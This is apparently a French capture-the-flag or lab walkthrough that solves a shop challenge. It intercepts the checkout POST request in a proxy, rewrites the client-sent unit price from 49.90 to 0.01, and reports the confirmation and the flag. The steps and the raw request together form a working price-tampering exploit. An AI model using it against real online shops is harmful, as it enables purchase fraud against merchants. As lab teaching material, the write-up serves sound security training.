1. Navigateur (connecté) → Catalogue → « Casque audio Nova ».
2. Onglet **Interception** → activer.
3. Navigateur → « Acheter maintenant » : la requête s'arrête dans l'onglet Interception :

```http
POST /checkout HTTP/1.1
Host: shop.lab
Cookie: session=sl_…
Content-Type: application/x-www-form-urlencoded

product_id=1&unit_price=49.90&qty=1
```

4. Remplacer `unit_price=49.90` par `unit_price=0.01` (une valeur nulle ou négative est refusée), puis **Transmettre**.
5. La page « Commande confirmée » indique un total de 0,01 € et la preuve.

Réponse : **`MJH{n3_j4m41s_f41r3_c0nf14nc3_4u_pr1x_cl13nt}`**. Le Repeater permet aussi de rejouer ce POST modifié.
